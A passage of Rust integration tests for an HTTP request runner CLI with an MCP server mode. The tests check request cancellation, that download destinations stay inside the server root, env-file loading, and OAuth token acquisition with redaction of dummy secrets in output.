    stdin.flush().unwrap();
    let deadline = Instant::now() + Duration::from_secs(5);
    while server.request_count() == before_cancel {
        assert!(Instant::now() < deadline, "slow request was never sent");
        thread::sleep(Duration::from_millis(10));
    }
    writeln!(
        stdin,
        "{}",
        serde_json::json!({
            "jsonrpc": "2.0",
            "method": "notifications/cancelled",
            "params": {"requestId": 1, "reason": "test cancellation"}
        })
    )
    .unwrap();
    stdin.flush().unwrap();
    drop(stdin);
    let deadline = Instant::now() + Duration::from_secs(8);
    let status = loop {
        if let Some(status) = child.try_wait().unwrap() {
            break status;
        }
        if Instant::now() >= deadline {
            let _ = child.kill();
            let _ = child.wait();
            panic!("suzi mcp did not exit after cancellation and stdin close");
        }
        thread::sleep(Duration::from_millis(10));
    };
    let stdout_bytes = out_rx.recv_timeout(Duration::from_secs(5)).unwrap();
    let stderr_bytes = err_rx.recv_timeout(Duration::from_secs(5)).unwrap();
    let stdout_text = String::from_utf8_lossy(&stdout_bytes).to_string();
    let stderr_text = String::from_utf8_lossy(&stderr_bytes).to_string();
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);
    assert_eq!(responses[&0]["error"], Value::Null);
    assert_eq!(
        server.request_count() - before_cancel,
        1,
        "cancelled run must not send the second request"
    );
}

#[test]
fn mcp_blocks_downloads_by_default_and_confines_download_destinations() {
    let dir = TestDir::new("mcpdownload");
    let outside = TestDir::new("mcpdownload-outside");
    let server = TestServer::start();
    let base = server.base();
    let outside_path = outside.path().join("escape.bin");
    dir.write(
        "outside.http",
        &format!(
            "# @name escape\n# @download {}\nGET {base}/download-binary\n",
            outside_path.display()
        ),
    );
    dir.write(
        "inside.http",
        &format!("# @name inside\n# @download downloads/out.bin\nGET {base}/download-binary\n"),
    );
    dir.write(
        "dot.http",
        &format!("# @name dot\n# @download .\nGET {base}/download-binary\n"),
    );
    let outside_pattern = format!("{}/outside.http", dir.path().display());
    let inside_pattern = format!("{}/inside.http", dir.path().display());
    let dot_pattern = format!("{}/dot.http", dir.path().display());
    let messages = [
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 0,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": outside_pattern}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": outside_pattern, "allow_mutating": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": inside_pattern, "allow_mutating": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": dot_pattern, "allow_mutating": true}}}),
    ];
    let mut input = messages
        .iter()
        .map(ToString::to_string)
        .collect::<Vec<_>>()
        .join("\n");
    input.push('\n');
    let before = server.request_count();
    let (status, stdout_text, stderr_text) = run_mcp_session(&dir, &[], &input);
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);

    let blocked = &responses[&1]["result"];
    assert_eq!(blocked["isError"], true, "{blocked}");
    let blocked_text = blocked["content"][0]["text"].as_str().unwrap();
    assert!(blocked_text.contains("@download"), "{blocked_text}");
    assert!(
        blocked_text.contains("allow_mutating=true"),
        "{blocked_text}"
    );
    assert!(blocked_text.contains("dry_run=true"), "{blocked_text}");

    let escaped = &responses[&2]["result"];
    assert_eq!(escaped["isError"], false, "{escaped}");
    let escaped_doc: Value =
        serde_json::from_str(escaped["content"][0]["text"].as_str().unwrap()).unwrap();
    let escaped_error = escaped_doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(
        escaped_error.contains("outside the server root"),
        "{escaped_doc}"
    );
    assert!(!outside_path.exists());

    let inside = &responses[&3]["result"];
    assert_eq!(inside["isError"], false, "{inside}");
    let inside_doc: Value =
        serde_json::from_str(inside["content"][0]["text"].as_str().unwrap()).unwrap();
    assert!(inside_doc["results"][0]["error"].is_null(), "{inside_doc}");
    assert_eq!(
        inside_doc["results"][0]["response"]["download"]["path"],
        "downloads/out.bin"
    );
    let expected = b"\x00\xff\xfePK\x03\x04binary-download-71-marker\x80\xfftail\r\n";
    let bytes = fs::read(dir.path().join("downloads/out.bin")).unwrap();
    assert_eq!(bytes, expected);
    assert_eq!(
        inside_doc["results"][0]["response"]["download"]["bytes"],
        expected.len()
    );

    let dot = &responses[&4]["result"];
    assert_eq!(dot["isError"], false, "{dot}");
    let dot_doc: Value = serde_json::from_str(dot["content"][0]["text"].as_str().unwrap()).unwrap();
    let dot_error = dot_doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(
        dot_error.contains("must be inside the server root"),
        "{dot_doc}"
    );
    assert_eq!(server.request_count() - before, 3);
}

#[test]
fn env_file_supplies_variables_and_redacts_env_file_secrets() {
    let dir = TestDir::new("envfile");
    let server = TestServer::start();
    dir.write(
        "vars.env",
        "# local env\n\nexport SUZI_IT_ENV_PLAIN = plain-env-value\nSINGLE_IT='literal-value'\nSUZI_SECRET_API_TOKEN=\"env-file-secret-4d2a\"\n",
    );
    dir.write(
        "env.http",
        &format!(
            "# @name echo\n# @assert status == 200\nGET {}/redact-echo?plain={{{{SUZI_IT_ENV_PLAIN}}}}&sq={{{{SINGLE_IT}}}}&tok={{{{secret:api_token}}}}\nX-Note: {{{{SUZI_IT_ENV_PLAIN}}}}\n",
            server.base()
        ),
    );

    let out = suzi(
        dir.path(),
        &["run", "env.http", "--env-file", "vars.env", "--dry-run"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let dry = stdout(&out);
    assert!(dry.contains("plain=plain-env-value"), "{dry}");
    assert!(dry.contains("tok=***"), "{dry}");
    assert!(dry.contains("  X-Note: plain-env-value\n"), "{dry}");
    assert!(!dry.contains("env-file-secret-4d2a"), "{dry}");
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &["run", "env.http", "--env-file", "vars.env", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    assert!(!text.contains("env-file-secret-4d2a"), "{text}");
    assert!(text.contains("plain-env-value"), "{text}");
    let value = json(&out);
    let url = value["results"][0]["url"].as_str().unwrap();
    assert!(url.contains("plain=plain-env-value"), "{url}");
    assert!(url.contains("tok=***"), "{url}");
    assert!(
        !value["results"][0]["response"]["body"]
            .as_str()
            .unwrap()
            .contains("env-file-secret-4d2a")
    );
    let request = server.requests().last().cloned().unwrap();
    assert!(
        request.target.contains("plain=plain-env-value"),
        "{}",
        request.target
    );
    assert!(
        request.target.contains("sq=literal-value"),
        "{}",
        request.target
    );
    assert!(
        request.target.contains("tok=env-file-secret-4d2a"),
        "{}",
        request.target
    );
    assert_eq!(
        request.headers.get("x-note").map(String::as_str),
        Some("plain-env-value")
    );
}

#[test]
fn env_file_process_env_wins_for_plain_and_secret() {
    let dir = TestDir::new("envfileprec");
    let server = TestServer::start();
    dir.write(
        "vars.env",
        "SUZI_IT_ENV_PREC=from-env-file\nSUZI_SECRET_API_TOKEN=env-file-secret-111\n",
    );
    dir.write(
        "prec.http",
        &format!(
            "# @assert status == 200\nGET {}/redact-echo?p={{{{SUZI_IT_ENV_PREC}}}}&t={{{{secret:api_token}}}}\n",
            server.base()
        ),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "prec.http", "--env-file", "vars.env", "--json"],
        &[
            ("SUZI_IT_ENV_PREC", "from-process"),
            ("SUZI_SECRET_API_TOKEN", "process-secret-222"),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    assert!(!text.contains("process-secret-222"), "{text}");
    assert!(!text.contains("env-file-secret-111"), "{text}");
    assert!(text.contains("p=from-process"), "{text}");
    let value = json(&out);
    let url = value["results"][0]["url"].as_str().unwrap();
    assert!(url.contains("p=from-process"), "{url}");
    assert!(url.contains("t=***"), "{url}");
    let request = server.requests().last().cloned().unwrap();
    assert!(
        request.target.contains("p=from-process"),
        "{}",
        request.target
    );
    assert!(
        request.target.contains("t=process-secret-222"),
        "{}",
        request.target
    );
    assert!(
        !request.target.contains("env-file-secret-111"),
        "{}",
        request.target
    );
}

#[test]
fn env_file_parse_and_missing_errors_exit_2_before_requests() {
    let dir = TestDir::new("envfileerr");
    let server = TestServer::start();
    dir.write("good.http", &format!("GET {}/ping\n", server.base()));
    dir.write("bad.env", "# comment\nVALID=1\nnot a valid line\n");

    let out = suzi(
        dir.path(),
        &["run", "good.http", "--env-file", "bad.env", "--json"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stdout(&out).is_empty(), "stdout: {}", stdout(&out));
    let err = stderr(&out);
    assert!(err.contains("bad.env:3:"), "{err}");
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &["run", "good.http", "--env-file", "missing.env", "--json"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stdout(&out).is_empty(), "stdout: {}", stdout(&out));
    let err = stderr(&out);
    assert!(
        err.contains("failed to read env file `missing.env`"),
        "{err}"
    );
    assert_eq!(server.request_count(), 0);
}

#[test]
fn oauth_client_credentials_acquires_caches_and_redacts() {
    let dir = TestDir::new("oauth");
    let server = TestServer::start();
    let secret = "oauth sec+ret&=/%~";
    let token = "oauth-bearer-token-7c3d";
    let base = server.base();
    let src = format!(
        "@base = {base}\n\
@oauth_client = client id&x\n\
@oauth_scope = read write\n\
# @name protected-1\n\
# @oauth client_credentials {{{{base}}}}/oauth/token client_id={{{{oauth_client}}}} client_secret={{{{secret:oauth_secret}}}} scope={{{{oauth_scope}}}}\n\
# @assert status == 200\n\
# @assert header x-oauth-seen contains Bearer\n\
GET {{{{base}}}}/oauth/protected?n=1\n\
###\n\
# @name protected-2\n\
# @oauth client_credentials {{{{base}}}}/oauth/token client_id={{{{oauth_client}}}} client_secret={{{{secret:oauth_secret}}}} scope={{{{oauth_scope}}}}\n\
# @assert status == 200\n\
GET {{{{base}}}}/oauth/protected?n=2\n"
    );
    dir.write("api.http", &src);

    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http"],
        &[("SUZI_SECRET_OAUTH_SECRET", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    assert!(human.contains("PASS  protected-1  200"), "{human}");
    assert!(human.contains("PASS  protected-2  200"), "{human}");
    assert!(!human.contains(secret), "{human}");
    assert!(!human.contains(token), "{human}");
    assert!(!stderr(&out).contains(secret));
    assert!(!stderr(&out).contains(token));

    let requests = server.requests();
    let token_requests: Vec<_> = requests
        .iter()
        .filter(|r| r.target == "/oauth/token")
        .collect();
    assert_eq!(token_requests.len(), 1, "expected one token call per run");
    let token_request = token_requests[0];
    assert_eq!(token_request.method, "POST");
    assert!(
        token_request
            .headers
            .get("content-type")
            .is_some_and(|v| v.starts_with("application/x-www-form-urlencoded")),
        "{:?}",
        token_request.headers
    );
    let form = form_pairs(&token_request.body);
    assert_eq!(
        form.get("grant_type").map(String::as_str),
        Some("client_credentials")
    );
    assert_eq!(
        form.get("client_id").map(String::as_str),
        Some("client id&x")
    );
    assert_eq!(form.get("client_secret").map(String::as_str), Some(secret));
    assert_eq!(form.get("scope").map(String::as_str), Some("read write"));
    assert_eq!(form.len(), 4, "{:?}", form);

    let protected: Vec<_> = requests
        .iter()
        .filter(|r| r.target.starts_with("/oauth/protected"))
        .collect();
    assert_eq!(protected.len(), 2);
    assert_eq!(protected[0].target, "/oauth/protected?n=1");
    assert_eq!(protected[1].target, "/oauth/protected?n=2");
    for req in protected {
        assert_eq!(
            req.headers.get("authorization").map(String::as_str),
            Some("Bearer oauth-bearer-token-7c3d")
        );
    }

    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    let err = stderr(&out);
    assert!(!text.contains(secret), "{text}");
    assert!(!text.contains(token), "{text}");
    assert!(!err.contains(secret), "{err}");
    assert!(!err.contains(token), "{err}");
    let token_count = server
        .requests()
        .iter()
        .filter(|r| r.target == "/oauth/token")
        .count();
    assert_eq!(token_count, 2, "expected one token call per run");
    assert_eq!(
        server
            .requests()
            .iter()
            .filter(|r| r.target.starts_with("/oauth/protected"))
            .count(),
        4
    );

    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    let results = value["results"].as_array().unwrap();
    assert_eq!(results.len(), 2);
    for result in results {
        assert_eq!(result["status"], 200);
        let body = result["response"]["body"].as_str().unwrap();
        assert!(body.contains("Bearer ***"), "{body}");
        assert!(!body.contains(token), "{body}");
        assert_eq!(result["response"]["headers"]["x-oauth-seen"], "Bearer ***");
    }
    assert_eq!(results[0]["assertions"][1]["actual"], "Bearer ***");
}

#[test]
fn oauth_explicit_authorization_skips_token_acquisition() {
    let dir = TestDir::new("oauth-explicit");
    let server = TestServer::start();
    dir.write(
        "manual.http",
        &format!(
            "# @oauth client_credentials {}/oauth/token client_id=c client_secret={{{{secret:oauth_never_used}}}} scope=read\n\
GET {}/oauth/protected?manual=1\n\
authorization: Bearer manual-token-123\n",
            server.base(),
            server.base()
        ),
    );

    let out = suzi(dir.path(), &["run", "manual.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let requests = server.requests();
    assert_eq!(requests.len(), 1, "{requests:?}");
    assert_eq!(requests[0].target, "/oauth/protected?manual=1");
    assert_eq!(
        requests[0].headers.get("authorization").map(String::as_str),
        Some("Bearer manual-token-123")
    );
    assert!(!stdout(&out).contains("oauth-bearer-token-7c3d"));
}

#[test]
fn oauth_token_failures_fail_request_without_sending_target() {
    let dir = TestDir::new("oauth-fail");
    let server = TestServer::start();
    let secret = "oauth-failure-secret-a1b2";
    let cases = [
        (
            "denied",
            "OAuth token request failed with HTTP 400",
            "oauth-denied-body-marker-444",
        ),
        (
            "badjson",
            "OAuth token response is not valid JSON",
            "oauth-badjson-marker-555",
        ),
        (
            "missing",
            "OAuth token response missing `access_token`",
            "oauth-missing-marker-666",
        ),
        (
            "empty",
            "OAuth token response has empty `access_token`",
            "oauth-empty-marker-777",
        ),
    ];
    for (mode, expected, marker) in cases {
        dir.write(
            &format!("fail-{mode}.http"),
            &format!(
                "# @name token-{mode}\n\
# @oauth client_credentials {}/oauth/token/{mode} client_id=client-{mode} client_secret={{{{secret:oauth_fail_secret}}}}\n\
GET {}/oauth/protected?mode={mode}\n",
                server.base(),
                server.base()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", &format!("fail-{mode}.http"), "--json"],
            &[("SUZI_SECRET_OAUTH_FAIL_SECRET", secret)],
        );
        assert_eq!(
            out.status.code(),
            Some(1),
            "{mode}: stdout={} stderr={}",
            stdout(&out),
            stderr(&out)
        );
        let text = stdout(&out);
        let err = stderr(&out);
        assert!(!text.contains(secret), "{mode}: {text}");
        assert!(!text.contains(marker), "{mode}: {text}");
        assert!(!text.contains("oauth-bearer-token-7c3d"), "{mode}: {text}");
        assert!(!err.contains(secret), "{mode}: {err}");
        assert!(!err.contains(marker), "{mode}: {err}");
        let value = json(&out);
        let result = &value["results"][0];
        assert_eq!(result["status"], Value::Null, "{mode}");
        assert!(result.get("response").is_none(), "{mode}");
        assert_eq!(result["error"], expected, "{mode}");
        let requests = server.requests();
        assert_eq!(
            requests
                .iter()
                .filter(|r| r.target == format!("/oauth/token/{mode}"))
                .count(),
            1,
            "{mode}"
        );
        assert_eq!(
            requests
                .iter()
                .filter(|r| r
                    .target
                    .starts_with(&format!("/oauth/protected?mode={mode}")))
                .count(),
            0,
            "{mode}"
        );
    }
}

#[test]
fn oauth_dry_run_skips_token_acquisition_and_auto_header() {
    let dir = TestDir::new("oauth-dry");
    let server = TestServer::start();
    dir.write(
        "dry.http",
        &format!(
            "# @name auto\n\
# @oauth client_credentials {}/oauth/token client_id=c client_secret={{{{secret:oauth_dry_never_set}}}}\n\
GET {}/oauth/protected?auto=1\n\
###\n\
# @name manual\n\
# @oauth client_credentials {}/oauth/token client_id=c client_secret={{{{secret:oauth_dry_never_set}}}}\n\
GET {}/oauth/protected?manual=1\n\
Authorization: Bearer manual-dry-token\n",
            server.base(),
            server.base(),
            server.base(),
            server.base()
        ),
    );

    let out = suzi_with_env(dir.path(), &["run", "dry.http", "--dry-run"], &[]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    assert!(text.contains("DRY-RUN  auto"), "{text}");
    assert!(text.contains("DRY-RUN  manual"), "{text}");
    assert!(text.contains("  Authorization: Bearer ***\n"), "{text}");
    assert_eq!(
        text.lines()
            .filter(|line| line.trim_start().starts_with("Authorization:"))
            .count(),
        1,
        "{text}"
    );
    assert!(!text.contains("oauth-bearer-token-7c3d"), "{text}");
    assert_eq!(server.request_count(), 0);
}

fn assert_no_leaks(out: &Output, leaks: &[&str], _label: &str) {
    let text = stdout(out);
    let err = stderr(out);
    for leak in leaks {
        assert!(!text.contains(leak), "stdout leaked sensitive data");
        assert!(!err.contains(leak), "stderr leaked sensitive data");
    }
}

#[test]
fn oauth_refresh_token_acquires_caches_and_redacts() {
    let dir = TestDir::new("oauth-refresh");
    let server = TestServer::start();
    let base = server.base();
    let refresh = "refresh-tok&en=123";
    let refresh2 = "refresh-other-456";
    let client_secret = "rt-sec+ret&=/";
    let token = "oauth-bearer-token-7c3d";
    let leaks = [refresh, refresh2, client_secret, token];
    let src = format!(
        "@base = {base}\n\
@client = client id&rt\n\
@client_secret = {client_secret}\n\
@refresh = {refresh}\n\
@refresh_other = {refresh2}\n\
@scope = read write\n\
# @name rt-1\n\
# @oauth refresh_token {{{{base}}}}/oauth/token refresh_token={{{{refresh}}}} client_id={{{{client}}}} client_secret={{{{client_secret}}}} scope={{{{scope}}}}\n\
# @assert status == 200\n\
# @assert header x-oauth-seen contains Bearer\n\
GET {{{{base}}}}/oauth/protected?rt={{{{refresh}}}}&secret={{{{client_secret}}}}\n\
###\n\
# @name rt-2\n\
# @oauth refresh_token {{{{base}}}}/oauth/token client_id={{{{client}}}} refresh_token={{{{refresh}}}} client_secret={{{{client_secret}}}} scope={{{{scope}}}}\n\
# @assert status == 200\n\
# @assert jsonpath $.seen == mismatch\n\
GET {{{{base}}}}/oauth/protected?n=2\n\
###\n\
# @name rt-3\n\
# @oauth refresh_token {{{{base}}}}/oauth/token client_id={{{{client}}}} refresh_token={{{{refresh_other}}}} client_secret={{{{client_secret}}}} scope={{{{scope}}}}\n\
# @assert status == 200\n\
GET {{{{base}}}}/oauth/protected?n=3\n"
    );
    dir.write("api.http", &src);

    let out = suzi(dir.path(), &["run", "api.http"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    assert!(human.contains("PASS  rt-1  200"), "{human}");
    assert!(human.contains("FAIL  rt-2  200"), "{human}");
    assert!(human.contains("PASS  rt-3  200"), "{human}");
    assert!(
        human.contains("  jsonpath $.seen == mismatch (actual: Bearer ***)"),
        "{human}"
    );
    assert_no_leaks(&out, &leaks, "refresh human");

    let requests = server.requests();
    let token_requests: Vec<_> = requests
        .iter()
        .filter(|r| r.target == "/oauth/token")
        .collect();
    assert_eq!(
        token_requests.len(),
        2,
        "expected one token call per distinct refresh token"
    );
    let forms: Vec<_> = token_requests.iter().map(|r| form_pairs(&r.body)).collect();
    assert_eq!(
        forms[0].get("grant_type").map(String::as_str),
        Some("refresh_token")
    );
    assert_eq!(
        forms[0].get("client_id").map(String::as_str),
        Some("client id&rt")
    );
    assert_eq!(
        forms[0].get("refresh_token").map(String::as_str),
        Some(refresh)
    );
    assert_eq!(
        forms[0].get("client_secret").map(String::as_str),
        Some(client_secret)
    );
    assert_eq!(
        forms[0].get("scope").map(String::as_str),
        Some("read write")
    );
    assert_eq!(forms[0].len(), 5, "{:?}", forms[0]);
    assert_eq!(
        forms[1].get("refresh_token").map(String::as_str),
        Some(refresh2)
    );
    assert_eq!(forms[1].len(), 5, "{:?}", forms[1]);
    let raw = &token_requests[0].body;
    assert!(raw.contains("grant_type=refresh_token"), "{raw}");
    assert!(raw.contains("client_id=client+id%26rt"), "{raw}");
    assert!(
        raw.contains("refresh_token=refresh-tok%26en%3D123"),
        "{raw}"
    );
    assert!(raw.contains("client_secret=rt-sec%2Bret%26%3D%2F"), "{raw}");
    assert!(raw.contains("scope=read+write"), "{raw}");
    let protected: Vec<_> = requests
        .iter()
        .filter(|r| r.target.starts_with("/oauth/protected"))
        .collect();
    assert_eq!(protected.len(), 3);
    for req in protected {
        assert_eq!(
            req.headers.get("authorization").map(String::as_str),
            Some("Bearer oauth-bearer-token-7c3d")
        );
    }

    let out = suzi(
        dir.path(),
        &["run", "api.http", "--json", "--junit", "report.xml"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    assert_no_leaks(&out, &leaks, "refresh json");
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 3, "passed": 2, "failed": 1})
    );
    let results = value["results"].as_array().unwrap();
    assert_eq!(results.len(), 3);
    assert_eq!(
        results[0]["url"],
        format!("{base}/oauth/protected?rt=***&secret=***")
    );
    assert_eq!(
        results[0]["response"]["headers"]["x-oauth-seen"],
        "Bearer ***"
    );
    let body = results[0]["response"]["body"].as_str().unwrap();
    assert!(body.contains("Bearer ***"), "{body}");
    assert_eq!(results[1]["assertions"][1]["actual"], "Bearer ***");
    assert_eq!(results[2]["url"], format!("{base}/oauth/protected?n=3"));
    let junit = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    assert!(junit.contains("Bearer ***"), "{junit}");
    for leak in leaks {
        assert!(!junit.contains(leak), "junit leaked sensitive data");
    }
    let requests = server.requests();
    assert_eq!(
        requests
            .iter()
            .filter(|r| r.target == "/oauth/token")
            .count(),
        4,
        "expected one token call per refresh token value per run"
    );
    assert_eq!(
        requests
            .iter()
            .filter(|r| r.target.starts_with("/oauth/protected"))
            .count(),
        6
    );
}

#[test]
fn oauth_authorization_code_pkce_caches_and_separates_inputs() {
    let dir = TestDir::new("oauth-code");
    let server = TestServer::start();
    let base = server.base();
    let token = "oauth-bearer-token-7c3d";
    let client_secret = "ac-sec+/=&";
    let code = "auth-code&x=1";
    let verifier = "pkce verifier+/=";
    let verifier2 = "pkce verifier two";
    let redirect = "http://app.example/callback?state=a&b=c";
    let leaks = [token, client_secret, code, verifier, verifier2];
    let src = format!(
        "@base = {base}\n\
@client = client id&ac\n\
@client_secret = {client_secret}\n\
@code = {code}\n\
@verifier = {verifier}\n\
@verifier2 = {verifier2}\n\
@redirect = {redirect}\n\
@scope = openid profile\n\
# @name ac-1\n\
# @oauth authorization_code {{{{base}}}}/oauth/token code_verifier={{{{verifier}}}} redirect_uri={{{{redirect}}}} scope={{{{scope}}}} client_id={{{{client}}}} code={{{{code}}}} client_secret={{{{client_secret}}}}\n\
# @assert status == 200\n\
# @assert jsonpath $.auth contains Bearer\n\
# @assert jsonpath $.target == mismatch\n\
GET {{{{base}}}}/redact-echo?code={{{{code}}}}&verifier={{{{verifier}}}}&secret={{{{client_secret}}}}\n\
###\n\
# @name ac-2\n\
# @oauth authorization_code {{{{base}}}}/oauth/token client_id={{{{client}}}} client_secret={{{{client_secret}}}} code={{{{code}}}} redirect_uri={{{{redirect}}}} code_verifier={{{{verifier}}}} scope={{{{scope}}}}\n\
# @assert status == 200\n\
GET {{{{base}}}}/oauth/protected?n=2\n\
###\n\
# @name ac-3\n\
# @oauth authorization_code {{{{base}}}}/oauth/token client_id={{{{client}}}} client_secret={{{{client_secret}}}} code={{{{code}}}} redirect_uri={{{{redirect}}}} code_verifier={{{{verifier2}}}} scope={{{{scope}}}}\n\
# @assert status == 200\n\
GET {{{{base}}}}/oauth/protected?n=3\n\
###\n\
# @name ac-4\n\
# @oauth authorization_code {{{{base}}}}/oauth/token client_id={{{{client}}}} code={{{{code}}}} redirect_uri={{{{redirect}}}}\n\
# @assert status == 200\n\
GET {{{{base}}}}/oauth/protected?n=4\n"
    );
    dir.write("api.http", &src);

    let out = suzi(
        dir.path(),
        &["run", "api.http", "--json", "--junit", "report.xml"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    assert_no_leaks(&out, &leaks, "code json");

    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 4, "passed": 3, "failed": 1})
    );
    let results = value["results"].as_array().unwrap();
    assert_eq!(results.len(), 4);
    assert_eq!(
        results[0]["url"],
        format!("{base}/redact-echo?code=***&verifier=***&secret=***")
    );
    assert_eq!(results[0]["assertions"][1]["actual"], "Bearer ***");
    let actual = results[0]["assertions"][2]["actual"].as_str().unwrap();
    assert!(
        actual.contains("code=***")
            && actual.contains("verifier=***")
            && actual.contains("secret=***"),
        "{actual}"
    );
    let body = results[0]["response"]["body"].as_str().unwrap();
    assert!(body.contains("Bearer ***"), "{body}");
    assert!(!body.contains(code), "{body}");
    assert!(!body.contains(verifier), "{body}");
    assert!(!body.contains(client_secret), "{body}");
    assert_eq!(
        results[0]["response"]["headers"]["x-echo-target"],
        "/redact-echo?code=***&verifier=***&secret=***"
    );
    assert_eq!(results[0]["response"]["headers"]["x-echo-custom"], "");
    for result in &results[1..] {
        assert_eq!(result["response"]["status"], 200);
        assert_eq!(result["assertions"][0]["passed"], true);
    }
    let junit = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    assert!(junit.contains("assertion failed: jsonpath $.target == mismatch (actual: /redact-echo?code=***&amp;verifier=***&amp;secret=***)"), "{junit}");
    for leak in leaks {
        assert!(!junit.contains(leak), "junit leaked sensitive data");
    }

    let requests = server.requests();
    let token_requests: Vec<_> = requests
        .iter()
        .filter(|r| r.target == "/oauth/token")
        .collect();
    assert_eq!(
        token_requests.len(),
        3,
        "expected ac-2 cached and ac-3/ac-4 separate"
    );
    let forms: Vec<_> = token_requests.iter().map(|r| form_pairs(&r.body)).collect();
    assert_eq!(forms[0].len(), 7, "{:?}", forms[0]);
    assert_eq!(
        forms[0].get("grant_type").map(String::as_str),
        Some("authorization_code")
    );
    assert_eq!(
        forms[0].get("client_id").map(String::as_str),
        Some("client id&ac")
    );
    assert_eq!(forms[0].get("code").map(String::as_str), Some(code));
    assert_eq!(
        forms[0].get("redirect_uri").map(String::as_str),
        Some(redirect)
    );
    assert_eq!(
        forms[0].get("client_secret").map(String::as_str),
        Some(client_secret)
    );
    assert_eq!(
        forms[0].get("code_verifier").map(String::as_str),
        Some(verifier)
    );
    assert_eq!(
        forms[0].get("scope").map(String::as_str),
        Some("openid profile")
    );
    let raw = &token_requests[0].body;
    assert!(raw.contains("grant_type=authorization_code"), "{raw}");
    assert!(raw.contains("client_id=client+id%26ac"), "{raw}");
    assert!(raw.contains("code=auth-code%26x%3D1"), "{raw}");
    assert!(
        raw.contains("redirect_uri=http%3A%2F%2Fapp.example%2Fcallback%3Fstate%3Da%26b%3Dc"),
        "{raw}"
    );
    assert!(raw.contains("client_secret=ac-sec%2B%2F%3D%26"), "{raw}");
    assert!(
        raw.contains("code_verifier=pkce+verifier%2B%2F%3D"),
        "{raw}"
    );
    assert!(raw.contains("scope=openid+profile"), "{raw}");
    assert_eq!(
        forms[1].get("code_verifier").map(String::as_str),
        Some(verifier2)
    );
    assert_eq!(forms[1].get("code").map(String::as_str), Some(code));
    assert_eq!(forms[2].len(), 4, "{:?}", forms[2]);
    assert!(!forms[2].contains_key("client_secret"));
    assert!(!forms[2].contains_key("code_verifier"));
    assert!(!forms[2].contains_key("scope"));
    assert_eq!(
        forms[2].get("grant_type").map(String::as_str),
        Some("authorization_code")
    );
    let protected: Vec<_> = requests
        .iter()
        .filter(|r| !r.target.starts_with("/oauth/token"))
        .collect();
    assert_eq!(protected.len(), 4);
    for req in protected {
        assert_eq!(
            req.headers.get("authorization").map(String::as_str),
            Some("Bearer oauth-bearer-token-7c3d")
        );
    }

    let out = suzi(dir.path(), &["run", "api.http"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    assert!(human.contains("PASS  ac-2  200"), "{human}");
    assert!(human.contains("FAIL  ac-1  200"), "{human}");
    assert!(
        human.contains(
            "jsonpath $.target == mismatch (actual: /redact-echo?code=***&verifier=***&secret=***)"
        ),
        "{human}"
    );
    assert_no_leaks(&out, &leaks, "code human");
}

#[test]
fn oauth_new_flows_explicit_authorization_and_dry_run_skip_acquisition() {
    let dir = TestDir::new("oauth-explicit-new");
    let server = TestServer::start();
    let base = server.base();
    let token = "oauth-bearer-token-7c3d";
    dir.write(
        "manual.http",
        &format!(
            "# @name refresh-manual\n\
# @oauth refresh_token {base}/oauth/token client_id=c client_secret={{{{secret:oauth_never_used}}}} refresh_token={{{{secret:oauth_never_used}}}}\n\
# @assert status == 200\n\
GET {base}/oauth/protected?manual=rt\n\
authorization: Bearer manual-token-123\n\
###\n\
# @name code-manual\n\
# @oauth authorization_code {base}/oauth/token client_id=c client_secret={{{{secret:oauth_never_used}}}} code={{{{secret:oauth_never_used}}}} redirect_uri=http://app.example/cb\n\
# @assert status == 200\n\
GET {base}/oauth/protected?manual=code\n\
Authorization: Bearer manual-token-456\n",
            base = base
        ),
    );
    let out = suzi(dir.path(), &["run", "manual.http", "--json"]);
